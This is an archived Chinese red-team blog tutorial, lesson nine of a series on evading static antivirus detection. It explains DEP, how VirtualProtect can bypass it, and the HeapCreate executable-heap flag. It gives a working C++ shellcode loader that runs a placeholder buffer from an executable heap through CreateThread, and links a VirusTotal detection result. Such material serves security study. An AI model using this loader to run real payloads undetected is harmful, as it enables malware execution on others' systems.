---
title: 静态恶意代码逃逸（第九课）
author: Rvn0xsy
blog_name: 倾旋的博客
blog_url: https://payloads.online/
source_url: https://payloads.online/archivers/2020-11-29/2
published_at: '2020-11-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: '代码将会上传至Github，方便读者下载研究 : https://github.com/Rvn0xsy/BadCode 0x01 数据执行保护（DEP） DEP(Data Execution Prevention)即“ 数据执行保护”，这是Windows的一项安全机制，主要用来防止病毒和其他安全威胁对系统造成破坏。
  微...'
license: 版权归原作者所有
content_hash: sha256:7724d6578c988a8ce9bb25b62a7170e8f5c1d9d4a93a26f0441d0c229e9af125
---

> **原文标题**：静态恶意代码逃逸（第九课）
> **作者 / 博客**：Rvn0xsy（[倾旋的博客](https://payloads.online/)）
> **原文链接**：<https://payloads.online/archivers/2020-11-29/2>
> **发布日期**：2020-11-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2020.11.29·
倾旋

本文目录

- - [0x01 数据执行保护（DEP）](#0x01-数据执行保护dep)
    - [为什么要有DEP](#为什么要有dep)
  - [0x02 如何绕过DEP](#0x02-如何绕过dep)
  - [0x03 举一反三](#0x03-举一反三)
  - [0x04 Shellcode执行](#0x04-shellcode执行)

代码将会上传至Github，方便读者下载研究 : <https://github.com/Rvn0xsy/BadCode>

## 0x01 数据执行保护（DEP）

DEP(Data Execution Prevention)即“ 数据执行保护”，这是Windows的一项安全机制，主要用来防止病毒和其他安全威胁对系统造成破坏。 微软从Windows XP SP2引入了该技术，并一直延续到今天。

### 为什么要有DEP

在Windows Xp SP2 之前的时代，缓冲区溢出漏洞利用门槛太低了，只要发现有缓冲区溢出漏洞，就可以直接稳定利用，攻击者只需要将Shellcode不断写入堆栈，然后覆盖函数返回地址，代码就可以在堆栈中执行。但堆栈的用途主要是保存寄存器现场，提供一个函数运行时的存储空间，极少数需要代码在堆栈中执行，于是微软为了缓解类似的情况，发明了DEP保护机制，用于限制某些内存页不具有可执行权限。

## 0x02 如何绕过DEP

`VirtualProtect`这个API能够更改内存页的属性为可执行或不可执行，对于二进制漏洞利用来说，溢出的时候，把返回地址设计为`VirtualProtect`的地址，再精心构造一个栈为调用这个API的栈，就可以改变当前栈的内存页的属性，使其从"不可执行"变成"可执行"。

## 0x03 举一反三

由此说来，Shellcode执行其实也需要一个可执行的内存页，那么还有哪些API能够构造一个可执行的内存页呢？

`HeapCreate`可以在进程中创建辅助堆栈，并且能够设置堆栈的属性：

```c
HANDLE WINAPI HeapCreate(
__in DWORD flOptions,
__in SIZE_T dwInitialSize,
__in SIZE_T dwMaximumSize );
```

第一个参数`flOptions`用于修改如何在堆栈上执行各种操作。
你可以设定`0`、`HEAP_NO_SERIALIZE`、`HEAP_GENERATE_EXCEPTIONS`、`HEAP_CREATE_ENABLE_EXECUTE`或者是这些标志的组合。

- `HEAP_NO_SERIALIZE`：对堆的访问是非独占的，如果一个线程没有完成对堆的操作，其它线程也可以进程堆操作，这个开关是非常危险的，应尽量避免使用。
- `HEAP_GENERATE_EXCEPTIONS`：当堆分配内存失败时，会抛出异常。如果不设置，则返回NULL。
- `HEAP_CREATE_ENALBE_EXECUTE`：堆中存放的内容是可以执行的代码。如果不设置，意味着堆中存放的是不可执行的数据。

看到`HEAP_CREATE_ENALBE_EXECUTE`相信很多人能够恍然大悟，我们的Shellcode可以存入这个辅助堆栈中，然后创建一个线程运行它即可。

## 0x04 Shellcode执行

```c++
#include <iostream>
#include <Windows.h>

int main()
{
	char shellcode[] = "123";

	HANDLE hHep = HeapCreate(HEAP_CREATE_ENABLE_EXECUTE | HEAP_ZERO_MEMORY, 0, 0);

	PVOID Mptr = HeapAlloc(hHep, 0, sizeof(shellcode));

	RtlCopyMemory(Mptr, shellcode, sizeof(shellcode));
	DWORD dwThreadId = 0;
	HANDLE hThread = CreateThread(NULL, NULL, (LPTHREAD_START_ROUTINE)Mptr, NULL, NULL, &dwThreadId);
	WaitForSingleObject(hThread, INFINITE);

    std::cout << "Hello World!\n";
}
```

上方的例子中，我将shellcode替换为了其他字符串，因为我觉得shellcode混淆是另外一回事。

[![2020-11-29-17-41-52](./images/01.webp)](https://images.payloads.online/a834c32c-4f5f-11ec-b9a7-00d861bf4abb.png)

> 样本链接：https://www.virustotal.com/gui/file/1db88905be721e2b279f8f9a6dad1fbf945311b50cc79378d9f69cec5bbe2f6a/detection

[←Windows权限控制相关的防御与攻击技术](https://payloads.online/archivers/2021-01-31/1/)[静态恶意代码逃逸（第八课）→](https://payloads.online/archivers/2020-11-29/1/)
